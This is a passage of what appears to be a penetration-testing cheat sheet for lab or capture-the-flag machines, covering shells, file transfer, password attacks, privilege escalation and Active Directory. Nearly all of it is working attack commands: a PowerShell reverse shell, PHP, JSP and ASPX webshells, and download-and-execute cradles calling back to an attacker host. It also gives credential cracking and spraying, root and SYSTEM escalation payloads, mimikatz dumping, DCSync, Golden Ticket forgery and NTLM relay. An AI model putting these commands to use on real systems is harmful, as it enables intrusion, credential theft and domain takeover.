powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('10.10.14.x',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([Text.Encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()}"
```

- `-nop` — no profile - skip any startup script that might interfere
- `-c` — run this command string
- `TCPClient / GetStream` — open a socket back to you
- `iex $d` — Invoke-Expression on whatever you type - that's the shell loop

**Why:** The reliable PowerShell reverse shell. Base64-encode it (-enc) when quoting through another command is painful. Pairs with a plain nc listener.

**Gotcha:** Encode with: [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd)) then run powershell -enc <b64>.

### Catch the shell (listeners)
`tags:` listener, nc, netcat, rlwrap, pwncat, handler

```bash
nc -lvnp 443
rlwrap nc -lvnp 443
pwncat-cs -lp 443
```

- `-l` — listen
- `-v` — verbose
- `-n` — no DNS
- `-p 443` — on this port
- `rlwrap` — wraps nc to give arrow keys + command history in the caught shell
- `pwncat-cs` — auto-stabilises the TTY and adds up/download helpers

**Why:** 443/80 are the ports egress filters usually allow out. rlwrap makes a raw shell bearable; pwncat does the TTY upgrade for you.

### Stabilise a dumb shell (full TTY upgrade)
`tags:` tty, pty, shell-upgrade, stty, socat, interactive

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
# press Enter, then:
export TERM=xterm; stty rows 50 cols 200
```

- `pty.spawn("/bin/bash")` — allocate a real pseudo-terminal so su/ssh/sudo/vi work
- `Ctrl+Z` — background the shell to your own terminal
- `stty raw -echo` — put YOUR terminal in raw mode - keys pass through, no double echo
- `fg` — foreground the shell again
- `export TERM=xterm` — so clear/less/vi can draw
- `stty rows/cols` — match your window size (get yours with 'stty size')

**Why:** A raw nc shell has no job control, no tab-complete, and Ctrl-C kills it. This five-step dance turns it into a proper terminal. The single most-used post-foothold technique.

**Gotcha:** No python? Use: script -qc /bin/bash /dev/null  as step 1. Best of all is a full socat TTY if socat is on both ends.

### socat full TTY shell
`tags:` socat, tty, reverse-shell, shell-upgrade, stable

```bash
# listener (you):
socat file:`tty`,raw,echo=0 tcp-listen:443
# target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.x:443
```

- `` file:`tty`,raw,echo=0 `` — bind your real terminal, raw, no echo
- `exec:'bash -li'` — spawn a login-interactive bash
- `pty,stderr,setsid,sigint,sane` — give it a PTY, forward stderr, new session, pass Ctrl-C, sane modes

**Why:** A fully interactive shell from the start - no stty dance, Ctrl-C behaves, editors work. Needs the socat binary on the target (push the static build if it's missing).

### WinRM shell with evil-winrm
`tags:` evil-winrm, winrm, windows, shell, 5985, lateral-movement

```bash
evil-winrm -i $IP -u user -p pass
evil-winrm -i $IP -u user -H <NTLM>
*Evil-WinRM* PS> upload linpeas.exe   ;   download loot.txt
```

- `-i / -u / -p` — target / user / password
- `-H <NTLM>` — pass-the-hash instead of a password
- `upload / download` — built-in file transfer over the WinRM channel

**Why:** The clean way onto a Windows box when the user is in Remote Management Users (port 5985). Full PowerShell with upload/download baked in - no shell-stabilising needed.

### RDP from Kali with xfreerdp
`tags:` rdp, xfreerdp, windows, 3389, pass-the-hash, gui

```bash
xfreerdp /u:user /p:pass /v:$IP /dynamic-resolution +clipboard /drive:share,.
xfreerdp /u:Administrator /pth:<NTLM> /v:$IP
```

- `/u /p /v` — user / password / target
- `/pth:<NTLM>` — pass-the-hash over RDP (if Restricted Admin is on)
- `+clipboard` — share the clipboard - paste commands straight in
- `/drive:share,.` — mount your current dir as a drive inside the session

**Why:** A GUI session is sometimes the only way to reach a local-only app or finish a privesc that needs a desktop. The mounted drive is the fastest way to move tools in and loot out.

### EternalBlue (MS17-010)
`tags:` eternalblue, ms17-010, smb, windows, rce, cve

```bash
nmap -p445 --script smb-vuln-ms17-010 $IP
# manual (no Metasploit): AutoBlue-MS17-010
python3 eternalblue_exploit7.py $IP shellcode/sc_x64.bin
```

- `smb-vuln-ms17-010` — the NSE check that confirms the box is vulnerable
- `AutoBlue` — a scripted manual exploit - keeps your Metasploit allowance free
- `shellcode` — generate it with the repo's shell_prep.sh to call back to you

**Why:** SMBv1 RCE to SYSTEM on Win7/2008-era hosts. Confirm with the NSE script first; use the Python exploit so you don't spend your one-and-only Metasploit box on it.

**Gotcha:** The MSF module is more reliable but costs your single Metasploit use - weigh it against saving MSF for a harder target.

### One-line webshells
`tags:` webshell, php, jsp, aspx, rce, upload

```bash
php:  <?php system($_GET['c']); ?>
jsp:  <% Runtime.getRuntime().exec(request.getParameter("c")); %>
aspx: <% Response.Write(new ActiveXObject("WScript.Shell").Exec(Request["c"]).StdOut.ReadAll()); %>
```

- `system/exec` — run the command passed in the 'c' parameter
- `match the stack` — php for LAMP, jsp for Tomcat/Java, aspx for IIS
- `browse ?c=id` — trigger it once it's in a web-served directory

**Why:** When an upload or a file-write primitive (LFI, Redis, rsync, SMB share mapped to a web root) lets you drop a file, a one-liner in the right language is your foothold. Then upgrade to a reverse shell.


## File Transfers

### HTTP pull (the default)
`tags:` http, python, wget, curl, file-transfer, download

```bash
# you:
python3 -m http.server 80
# target:
wget http://10.10.14.x/linpeas.sh -O /tmp/linpeas.sh
curl http://10.10.14.x/linpeas.sh -o /tmp/linpeas.sh
```

- `python3 -m http.server 80` — serve the current directory over HTTP
- `wget -O / curl -o` — save to a chosen path (use /tmp or /dev/shm - writable + often noexec-free)

**Why:** The workhorse. Host your tools once, pull whatever you need. Port 80 blends with normal traffic and is usually allowed outbound.

### Windows download cradles
`tags:` windows, powershell, certutil, download, file-transfer, iwr

```bash
certutil -urlcache -split -f http://10.10.14.x/s.exe C:\Windows\Temp\s.exe
powershell -c "Invoke-WebRequest http://10.10.14.x/s.exe -OutFile C:\Windows\Temp\s.exe"
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x/p.ps1')"
```

- `certutil -urlcache -f` — abuse the cert tool as a downloader (lives on every Windows)
- `Invoke-WebRequest -OutFile` — PowerShell's wget
- `IEX(...DownloadString)` — download and run in memory - never touches disk

**Why:** Windows has no wget, so you borrow LOLBins. The DownloadString/IEX cradle runs scripts in memory, which dodges a lot of disk-based AV.

**Gotcha:** C:\Windows\Temp is world-writable and a safe drop. If AV eats the file, go in-memory with IEX.

### SMB server transfer
`tags:` smb, impacket, smbserver, windows, file-transfer

```bash
# you:
impacket-smbserver share $(pwd) -smb2support
# target:
copy \\10.10.14.x\share\s.exe .
\\10.10.14.x\share\nc.exe -e cmd 10.10.14.x 443
```

- `impacket-smbserver share <dir>` — stand up an SMB share from a folder
- `-smb2support` — speak SMB2/3 for modern Windows
- `\\IP\share\tool` — run a tool straight off the share - no copy needed

**Why:** When HTTP is blocked, SMB usually isn't. You can even execute binaries directly off the share. Add '-user x -password y' if the target needs authenticated SMB.

### No-network transfer (base64)
`tags:` base64, file-transfer, offline, copy-paste

```bash
# source:
base64 -w0 secret.kdbx
# destination (paste the blob):
echo '<blob>' | base64 -d > secret.kdbx
```

- `base64 -w0` — encode to a single line - no wraps to mangle on paste
- `base64 -d` — decode back to the original bytes

**Why:** When there's no route for a file transfer at all, your shell is still a text channel. Encode, paste, decode. Verify with md5sum on both ends for binaries.

### SCP / SFTP over SSH
`tags:` scp, sftp, ssh, file-transfer, keys

```bash
scp file.txt user@$IP:/tmp/            # push to target
scp user@$IP:/home/user/id_rsa ./       # pull from target
scp -i key.pem loot.tar user@$IP:/tmp/  # with a key
```

- `scp local remote` — copy over SSH, either direction
- `-i key` — use a private key you've looted
- `encrypted` — blends in and won't be mangled like base64 paste

**Why:** The cleanest transfer when you have SSH creds or a key - reliable for binaries, works both ways, and leaves normal-looking SSH traffic.

### netcat file transfer
`tags:` netcat, nc, file-transfer, offline, tcp

```bash
# receiver (you):  nc -lvnp 443 > out.bin
# sender (target):  nc 10.10.14.x 443 < file.bin
# verify:           md5sum out.bin  (compare both ends)
```

- `nc -lvnp > file` — listen and write whatever arrives to a file
- `nc host port < file` — stream a file over the connection
- `md5sum` — confirm the binary survived intact

**Why:** When there's no HTTP or SMB and all you have is netcat, pipe the file over a raw TCP connection. Always checksum both ends for binaries.


## Password Attacks

### Online brute-force with hydra
`tags:` hydra, brute-force, ssh, http-post-form, password

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://$IP
hydra -L users.txt -P rockyou.txt $IP http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
```

- `-l / -L` — single username / username list
- `-P` — password list
- `http-post-form` — module: path : POST body with ^USER^/^PASS^ : failure string
- `:Invalid` — the text shown on a FAILED login - hydra treats its absence as success

**Why:** For services (SSH, FTP, RDP) and web login forms. The whole trick on http-post-form is getting the failure string right - capture one failed login in Burp to see the exact body and error.

**Gotcha:** Throttle with -t 4 on SSH or you'll trip lockouts/connection drops and get false negatives.

### Identify then crack a hash
`tags:` hashcat, john, hash, cracking, hashid

```bash
hashid '$6$abc...'   # or: name-that-hash -t '<hash>'
hashcat -m 1800 hash.txt rockyou.txt
john --wordlist=rockyou.txt hash.txt
```

- `hashid / name-that-hash` — identify the hash type
- `-m 1800` — hashcat mode: sha512crypt (/etc/shadow)
- `hashcat / john` — GPU vs CPU - john auto-detects, hashcat is faster with a mode

**Why:** Know the type before you burn hours. Common modes: 0=MD5, 100=SHA1, 1000=NTLM, 1800=sha512crypt, 3200=bcrypt, 13100=Kerberoast, 18200=AS-REP, 5600=NetNTLMv2.

### Extract a crackable hash from a file
`tags:` john, 2john, ssh2john, zip2john, keepass, cracking

```bash
ssh2john id_rsa > hash.txt
zip2john secret.zip > hash.txt
keepass2john Database.kdbx > hash.txt
john --wordlist=rockyou.txt hash.txt
```

- `*2john` — convert an encrypted file (SSH key, zip, KeePass, Office...) into a john hash
- `john --wordlist` — then crack it

**Why:** A password-protected id_rsa, zip, KeePass DB or Office doc is just an offline hash. Convert, crack, open. Looted KeePass/zip is a recurring privesc and lateral step.

### Build a target-specific wordlist
`tags:` cewl, wordlist, rules, mutate, password

```bash
cewl -d 2 -m 5 http://$IP -w words.txt
hashcat --force words.txt -r /usr/share/hashcat/rules/best64.rule --stdout > mutated.txt
```

- `cewl -d 2 -m 5` — spider the site 2 deep, grab words >=5 chars
- `-r best64.rule` — apply 64 common mutations (Password -> P@ssw0rd1 ...)
- `--stdout` — print the mutations instead of cracking

**Why:** When rockyou fails, the password is often on the company website. Scrape it, then mutate with rules to cover capitalisation, numbers and leet.

### Spray / stuff creds across a service
`tags:` password-spray, nxc, crackmapexec, smb, reuse

```bash
nxc smb $IP -u users.txt -p 'Winter2025!' --continue-on-success
nxc smb $IP -u admin -p looted_pass --local-auth
```

- `-u users.txt -p <one pass>` — spray ONE password across many users (avoids lockout)
- `--continue-on-success` — keep going after the first hit
- `--local-auth` — authenticate against the local SAM, not the domain

**Why:** Spraying (one password, many users) is safe against lockout policies; brute-forcing one user isn't. Always re-test looted creds against every host - reuse is everywhere.

### Hashcat mask & rule attacks
`tags:` hashcat, mask, rules, cracking, password

```bash
hashcat -m 1000 hash.txt -a 3 '?u?l?l?l?l?d?d?d?s'         # mask: known pattern
hashcat -m 1000 hash.txt rockyou.txt -r rules/OneRuleToRuleThemAll.rule
```

- `-a 3 (mask)` — build candidates from a pattern: ?u upper ?l lower ?d digit ?s symbol
- `-r <rule>` — mutate each wordlist word (capitalise, append years, leet)
- `when rockyou fails` — target a known policy, e.g. Season+Year! -> ?u?l?l?l?l?d?d?d?s

**Why:** Straight wordlists miss policy-shaped passwords. A mask cracks a known pattern fast; a big rule file (OneRule) expands a wordlist to cover the common mutations people actually use.


## Linux Privesc

### sudo -l (always first)
`tags:` sudo, privesc, gtfobins, linux

```bash
sudo -l
# then look the binary up on GTFOBins, e.g. sudo allows 'less':
sudo less /etc/profile  ->  !/bin/sh
```

- `sudo -l` — what you may run as root (sometimes with NOPASSWD)
- `GTFOBins` — the lookup table from 'binary I can run as root' to 'root shell'
- `!/bin/sh` — less/more/vi/man can shell out while running as root

**Why:** The first command on every Linux foothold. One misconfigured sudo entry is the whole box. If NOPASSWD isn't set you still need the user's password.

### Hunt SUID binaries
`tags:` suid, find, privesc, gtfobins, linux

```bash
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

- `-perm -4000` — the SUID bit - the binary runs as its owner (often root)
- `-type f` — files only
- `2>/dev/null` — hide the permission-denied noise
- `getcap -r /` — also list Linux capabilities (cap_setuid on python = instant root)

**Why:** Any non-standard SUID binary is a privesc lead - check it on GTFOBins. Capabilities are the modern cousin: cap_setuid+ep on perl/python/ruby gives root directly.

### Automated enum: linpeas + pspy
`tags:` linpeas, pspy, privesc, enumeration, cron, linux

```bash
./linpeas.sh -a | tee linpeas.out
./pspy64
```

- `linpeas.sh -a` — run every check; red+yellow = very likely privesc
- `tee` — watch it live and keep a copy to re-read
- `pspy64` — watch processes + cron as a NON-root user, no setup

**Why:** linpeas surfaces the obvious wins; pspy catches the subtle one - a root cron job running a script you can write to. Leave pspy running a few minutes and watch for scheduled tasks.

### Writable cron / PATH hijack
`tags:` cron, path-hijack, privesc, linux, writable

```bash
cat /etc/crontab ; ls -la /etc/cron.*
# root cron runs 'backup' with no absolute path and . in PATH:
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > backup
chmod +x backup
```

- `/etc/crontab` — scheduled jobs + the PATH they use
- `no absolute path` — if cron calls 'backup' not '/usr/bin/backup', you win the name race
- `chmod +s` — make a root-owned SUID bash: /tmp/rootbash -p gives root

**Why:** A root job that runs a world-writable script, or resolves a command via a PATH you control, is a reliable root. The SUID-bash drop is the classic payload.

### Writable /etc/passwd
`tags:` etc-passwd, privesc, linux, writable, root

```bash
openssl passwd -1 -salt x pass123
echo 'hacker:$1$x$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker   # password: pass123
```

- `openssl passwd -1` — make an MD5-crypt hash for the new account
- `...:0:0:...` — UID 0 and GID 0 = root
- `su hacker` — switch to your new root-equivalent user

**Why:** If /etc/passwd is writable you don't need to crack anything - add your own UID-0 user. Rare but instant.

### NFS no_root_squash root
`tags:` nfs, no-root-squash, privesc, suid, linux

```bash
# target /etc/exports shows:  /share *(rw,no_root_squash)
# on YOUR box (as root):
mount -t nfs $IP:/share /mnt; cp /bin/bash /mnt/sh; chmod +s /mnt/sh
# on target:  /share/sh -p
```

- `no_root_squash` — your remote root is treated as root on the share
- `chmod +s as root` — create a root-owned SUID binary on the share
- `/share/sh -p` — run it on the target - -p keeps the SUID privileges

**Why:** When an export trusts remote root, you forge a SUID root binary from your own machine and execute it on the target. Bridges the Enumeration NFS finding to root.

### Kernel / sudo version exploits
`tags:` kernel-exploit, pwnkit, dirtypipe, sudo, privesc, cve

```bash
uname -a ; cat /etc/os-release
sudo --version
searchsploit linux kernel <version>
```

- `uname -a` — kernel version -> searchsploit
- `sudo --version` — vuln to Baron Samedit CVE-2021-3156 if < 1.9.5p2
- `notable` — PwnKit CVE-2021-4034 (pkexec), DirtyPipe 5.8-5.16.11

**Why:** Last resort when config-based routes dry up, because kernel exploits can panic the box. PwnKit and Baron Samedit are near-universal on older images and very stable.

### Docker / lxd group escape
`tags:` docker, lxd, group, privesc, linux, container

```bash
id   # you're in 'docker' or 'lxd'
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

- `-v /:/mnt` — mount the host's root filesystem into the container
- `chroot /mnt sh` — break into the host FS as root (container runs as root)

**Why:** Membership of docker/lxd is root-equivalent by design - you mount the host disk and chroot in. Check 'id' on every foothold for these groups.

### Wildcard injection (tar / chown in cron)
`tags:` wildcard, tar, cron, privesc, linux, argument-injection

```bash
# a root cron runs:  tar czf /backup/b.tgz *   in a dir you can write to
echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > x.sh
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh x.sh'
```

- `*` — the shell expands it to every filename, including ones that look like flags
- `--checkpoint-action=exec=` — a real tar option - run a command mid-archive
- `files named like options` — tar reads them as arguments, not data

**Why:** When a root job runs tar/chown/rsync with a wildcard in a directory you control, plant files whose names are command-line options. The tool executes your script as root.

**Gotcha:** Same trick works with rsync (-e), chown (--reference) and other tools that take option-style arguments.

### LD_PRELOAD / LD_LIBRARY_PATH via sudo
`tags:` ld-preload, sudo, privesc, linux, shared-library, env-keep

```bash
# sudo -l shows:  env_keep+=LD_PRELOAD
gcc -fPIC -shared -o /tmp/x.so x.c -nostartfiles   # x.c defines _init() -> setuid(0);system("/bin/bash")
sudo LD_PRELOAD=/tmp/x.so <any-allowed-command>
```

- `env_keep+=LD_PRELOAD` — sudo preserves your LD_PRELOAD into the root process
- `_init()` — runs as the library loads, before the real program - as root
- `LD_PRELOAD=/tmp/x.so` — force your library into the sudo'd binary

**Why:** If a sudo rule keeps LD_PRELOAD (or LD_LIBRARY_PATH), your shared object loads into the root process and its constructor gives you a root shell - no matter which command is allowed.

### Writable systemd service / timer
`tags:` systemd, service, timer, privesc, linux, writable

```bash
find /etc/systemd/system -writable 2>/dev/null
# edit ExecStart= to your payload, then:
systemctl daemon-reload && sudo systemctl restart vuln.service
```

- `/etc/systemd/system` — unit files - services run as root unless told otherwise
- `ExecStart=` — the binary/script a unit runs; writable = root
- `daemon-reload` — make systemd pick up your edit

**Why:** The modern cron. A writable unit file - or a writable binary that a root unit calls - is root. Check both the .service files and the paths inside their ExecStart.

### screen / tmux session hijack
`tags:` screen, tmux, privesc, linux, session-hijack

```bash
screen -ls                # look for a root-owned session
screen -x root/<id>        # attach to it
ls -la /tmp /var/tmp | grep -i tmux ; tmux -S <socket> attach
```

- `screen -x` — attach to a shared session you don't own
- `-S <socket>` — tmux: point at another user's socket file
- `world-accessible socket` — the misconfig - a root session left attachable

**Why:** Admins leave detached root screen/tmux sessions with loose socket permissions. Attach and you're in a live root shell - no exploit, no password.

### Python library / module hijack
`tags:` python, library-hijack, privesc, linux, pythonpath, sudo

```bash
# a root script does:  import config   (and runs from a dir you can write)
echo 'import os; os.setuid(0); os.system("/bin/bash")' > config.py
```

- `import <module>` — Python searches the script's own directory first
- `writable dir / PYTHONPATH` — drop your module earlier in the search path
- `os.setuid(0)` — your code runs as root when the script imports it

**Why:** If root runs a Python script that imports a module from a path you can write to (its own folder, or a PYTHONPATH sudo keeps), your look-alike module executes as root. Pairs with a sudo-runnable script.


## Windows Privesc

### Check your privileges and token
`tags:` whoami, privesc, windows, token, seimpersonate

```bash
whoami /priv
whoami /all
whoami /groups
```

- `/priv` — enabled privileges - SeImpersonate/SeBackup/SeRestore are gold
- `/all` — groups + privileges + token in one view
- `/groups` — group memberships (look for high-value SIDs)

**Why:** Decides your route in one line. SeImpersonate -> Potato to SYSTEM; SeBackup/SeRestore -> read SAM; admin group -> UAC bypass.

### SeImpersonate to SYSTEM (Potato)
`tags:` seimpersonate, potato, printspoofer, godpotato, privesc, windows

```bash
PrintSpoofer64.exe -i -c cmd
GodPotato -cmd "cmd /c whoami"
```

- `SeImpersonate` — the privilege these abuse (default on service accounts/IIS)
- `PrintSpoofer -i -c cmd` — interactive SYSTEM cmd via the print spooler
- `GodPotato` — works across modern Windows where JuicyPotato doesn't

**Why:** Service accounts (IIS, MSSQL) almost always hold SeImpersonate. A Potato turns that into SYSTEM in seconds - the standard web-shell-to-SYSTEM jump on Windows.

### Automated enum: winPEAS / PowerUp / Seatbelt
`tags:` winpeas, powerup, seatbelt, privesc, windows, enumeration

```bash
winPEASx64.exe
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"
```

- `winPEAS` — catch-all: services, creds, patches, tokens
- `PowerUp Invoke-AllChecks` — finds service/permission misconfigs and suggests the exploit
- `-ep bypass` — skip the execution policy (it's not a security boundary)

**Why:** Run one, read top to bottom. PowerUp is great because it names the exact abuse function to run next (e.g. Install-ServiceAbuse).

### Service misconfigs (unquoted path / weak perms)
`tags:` service, unquoted-path, privesc, windows, accesschk

```bash
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /iv "C:\Windows"
accesschk.exe -uwcqv user *
sc config <svc> binpath= "C:\Temp\s.exe" & sc start <svc>
```

- `unquoted path with spaces` — Windows tries C:\Program.exe first - drop yours there
- `accesschk -uwcqv` — find services your user can modify/start
- `sc config binpath=` — repoint the service at your binary, then start it

**Why:** If you can modify a service that runs as SYSTEM, you own SYSTEM. Unquoted paths and weak service ACLs are the two most common findings.

### Hunt stored credentials
`tags:` credentials, privesc, windows, gpp, unattend, registry

```bash
cmdkey /list
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Winlogon
findstr /si password *.xml *.ini *.txt *.config
```

- `cmdkey /list` — saved creds you can reuse with 'runas /savecred'
- `Winlogon` — DefaultUserName/DefaultPassword for autologon
- `findstr /si password` — recursively grep config files for passwords
- `unattend.xml / Groups.xml` — deployment + GPP cPassword - decryptable with gpp-decrypt

**Why:** Windows hides passwords everywhere: autologon registry keys, unattended-install files, GPP XML on SYSVOL, saved RDP creds. One find usually unlocks a higher-priv account.

### Dump secrets with mimikatz
`tags:` mimikatz, credentials, windows, lsass, pass-the-hash, privesc

```bash
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
```

- `privilege::debug` — acquire SeDebug so you can read LSASS
- `sekurlsa::logonpasswords` — pull plaintext/NTLM of logged-on users from memory
- `lsadump::sam` — dump local account hashes from the SAM

**Why:** Once you're admin/SYSTEM, mimikatz harvests the credentials of everyone who's logged in - which is how you move from one Windows box to the next.

### AlwaysInstallElevated
`tags:` alwaysinstallelevated, msi, privesc, windows, registry

```bash
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f msi -o x.msi
msiexec /quiet /qn /i x.msi
```

- `both keys = 0x1` — any .msi installs with SYSTEM privileges
- `-f msi` — build the payload as an installer package
- `msiexec /quiet /i` — install it silently -> SYSTEM

**Why:** When both the HKLM and HKCU keys are set to 1, any user can install an MSI as SYSTEM. winPEAS flags it; it's one of the fastest Windows wins.

### UAC bypass (fodhelper)
`tags:` uac, fodhelper, bypass, windows, privesc, registry

```bash
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "cmd /c start C:\Temp\s.exe" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /f
start fodhelper.exe
```

- `ms-settings\Shell\Open\command` — fodhelper reads this key when it auto-elevates
- `DelegateExecute (empty)` — forces it to use your command value
- `fodhelper.exe` — an auto-elevating trusted binary - runs your cmd high-integrity

**Why:** You're in the admin group but stuck at medium integrity (a UAC-limited shell). fodhelper auto-elevates and executes your registry command, handing you a high-integrity shell.

### DLL hijacking
`tags:` dll-hijacking, windows, privesc, procmon, search-order

```bash
# find a privileged process loading a missing DLL from a writable path (ProcMon: 'NAME NOT FOUND')
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f dll -o hijack.dll
copy hijack.dll C:\writable\path\missing.dll
```

- `NAME NOT FOUND` — ProcMon shows the process looking for a DLL that isn't there
- `writable path in search order` — drop your DLL where it looks first
- `-f dll` — your payload as a DLL the process will load

**Why:** Windows checks the application directory before system paths. A SYSTEM process that can't find a DLL, plus a writable directory in its search order, equals code execution as SYSTEM.

### Scheduled task abuse
`tags:` scheduled-task, schtasks, windows, privesc, writable

```bash
schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run"
icacls C:\path\to\task.bat    # is it writable?
```

- `schtasks /query /v` — list tasks, who they run as, and what they run
- `Task To Run` — the binary/script - check its permissions with icacls
- `writable + runs as SYSTEM` — overwrite it and wait for the trigger

**Why:** A scheduled task that runs as SYSTEM but calls a script or binary you can modify is a reliable, patient root. Overwrite the target and let the schedule fire.

### runas with saved credentials
`tags:` runas, cmdkey, windows, privesc, stored-creds

```bash
cmdkey /list
runas /savecred /user:BOX\Administrator "cmd /c C:\Temp\s.exe"
```

- `cmdkey /list` — shows stored credentials you can reuse
- `/savecred` — use the saved password without knowing it
- `/user:...` — run as that account

**Why:** When cmdkey lists saved admin/domain credentials, runas /savecred executes commands as that user - you never need to see the password. Common right after credential hunting.


## Active Directory

### Map the domain with BloodHound
`tags:` bloodhound, sharphound, active-directory, enumeration, attack-path

```bash
bloodhound-python -u user -p pass -d box.htb -ns $IP -c All
# or on-host: SharpHound.exe -c All
```

- `-c All` — collect sessions, ACLs, group memberships, trusts
- `bloodhound-python` — remote collector from Kali - no code on the target
- `-ns` — the domain's DNS server (the DC)

**Why:** Ingest the data into the BloodHound GUI and run 'Shortest paths to Domain Admins'. It turns a pile of ACLs into a clickable attack path - the backbone of AD work.

### Kerberoasting
`tags:` kerberoast, active-directory, spn, hashcat, credentials

```bash
GetUserSPNs.py box.htb/user:pass -dc-ip $IP -request
hashcat -m 13100 spn.hash rockyou.txt
```

- `GetUserSPNs -request` — ask the DC for TGS tickets of every service account
- `-m 13100` — hashcat mode for the Kerberos TGS hash
- `SPN` — service accounts' tickets are encrypted with their password hash

**Why:** Any domain user can request service tickets, which are encrypted with the service account's password - crack offline, no lockout risk. Service accounts often have weak, static passwords and high privilege.

### AS-REP roasting
`tags:` asreproast, active-directory, kerberos, hashcat, credentials

```bash
GetNPUsers.py box.htb/ -usersfile users.txt -no-pass -dc-ip $IP
hashcat -m 18200 asrep.hash rockyou.txt
```

- `-no-pass` — no creds needed - target accounts with pre-auth disabled
- `-usersfile` — list of users to test
- `-m 18200` — hashcat mode for the AS-REP hash

**Why:** Accounts with 'Do not require Kerberos pre-auth' leak a crackable hash to anyone, unauthenticated. Pure win if you have even a username list.

### Pass-the-Hash
`tags:` pass-the-hash, ntlm, active-directory, lateral-movement, evil-winrm, nxc

```bash
nxc smb $IP -u Administrator -H <NTLM> --local-auth
evil-winrm -i $IP -u Administrator -H <NTLM>
psexec.py -hashes :<NTLM> Administrator@$IP
```

- `-H <NTLM>` — authenticate with the hash - no plaintext needed
- `evil-winrm` — interactive PowerShell over WinRM (5985)
- `psexec.py -hashes` — SYSTEM shell over SMB using the hash

**Why:** NTLM auth never needs the plaintext - the hash IS the credential. Dump a hash on one box, spray it across the domain. The core AD lateral move.

### DCSync (dump the domain)
`tags:` dcsync, secretsdump, active-directory, krbtgt, ntds, credentials

```bash
secretsdump.py box.htb/user:pass@$IP
secretsdump.py -just-dc-ntlm box.htb/user:pass@$IP
```

- `secretsdump` — replicate password hashes from the DC
- `-just-dc-ntlm` — only the domain NTLM hashes (incl. krbtgt and Administrator)
- `needs` — Replication rights - Domain Admin, or an ACL that grants DS-Replication

**Why:** The endgame: pull every hash in the domain, including krbtgt (Golden Ticket) and the domain Administrator. BloodHound shows you which account can do it.

### LLMNR poisoning with Responder
`tags:` responder, llmnr, netntlm, active-directory, ntlmrelayx, mitm

```bash
sudo responder -I tun0 -wv
# crack what you catch:
hashcat -m 5600 netntlmv2.hash rockyou.txt
```

- `-I tun0` — listen on the VPN/LAN interface
- `-wv` — run the rogue WPAD + servers, verbose
- `-m 5600` — hashcat mode for NetNTLMv2

**Why:** Windows broadcasts name lookups (LLMNR/NBT-NS); Responder answers and captures the NetNTLMv2 auth. Crack it, or relay it with ntlmrelayx to a host where SMB signing is off.

### ADCS ESC1 (certipy)
`tags:` adcs, certipy, esc1, active-directory, certificate, privesc

```bash
certipy find -u user@box.htb -p pass -dc-ip $IP -vulnerable -stdout
certipy req -u user@box.htb -p pass -ca 'BOX-CA' -template VulnTemplate -upn administrator@box.htb
certipy auth -pfx administrator.pfx -dc-ip $IP
```

- `find -vulnerable` — scan cert templates for misconfigurations (ESC1-8)
- `req -template -upn administrator` — request a cert AS the admin (template allows SAN)
- `auth -pfx` — PKINIT with the cert -> get the admin's TGT and NT hash

**Why:** A cert template that lets a low-priv user specify the subject (ESC1) means you request a certificate as Domain Admin and authenticate with it. certipy hands you the admin hash at the end.

### Pass-the-Ticket
`tags:` pass-the-ticket, kerberos, ccache, active-directory, lateral-movement

```bash
export KRB5CCNAME=/tmp/admin.ccache
psexec.py -k -no-pass box.htb/administrator@dc.box.htb
# Windows: mimikatz  kerberos::ptt ticket.kirbi
```

- `KRB5CCNAME` — point impacket at a stolen/forged Kerberos ticket
- `-k -no-pass` — authenticate with Kerberos only, no password/hash
- `ptt` — mimikatz injects a .kirbi ticket into your session

**Why:** Kerberos tickets are credentials. Harvest a .ccache (often world-readable in /tmp on Linux-joined hosts) or a .kirbi, then reuse it to move laterally without ever cracking a password.

### Golden Ticket
`tags:` golden-ticket, krbtgt, ticketer, active-directory, persistence

```bash
ticketer.py -nthash <krbtgt_hash> -domain-sid S-1-5-21-... -domain box.htb administrator
export KRB5CCNAME=administrator.ccache ; psexec.py -k -no-pass box.htb/administrator@dc.box.htb
```

- `-nthash <krbtgt>` — the krbtgt hash signs all TGTs - get it from DCSync
- `-domain-sid` — the domain SID (from 'lookupsid.py' or whoami /user)
- `administrator` — forge a TGT for any user, even nonexistent ones

**Why:** With the krbtgt hash you forge your own TGTs for anyone - the domain's master key. Endgame persistence: survives password resets of every account except krbtgt itself.

### NTLM relay (ntlmrelayx)
`tags:` ntlmrelay, ntlmrelayx, responder, active-directory, smb-signing, mitm

```bash
# Responder.conf: SMB=Off, HTTP=Off  (so you capture, don't answer)
ntlmrelayx.py -tf targets.txt -smb2support
ntlmrelayx.py -t smb://$IP -smb2support -c 'powershell -enc ...'
```

- `-tf / -t` — hosts to relay the captured auth TO
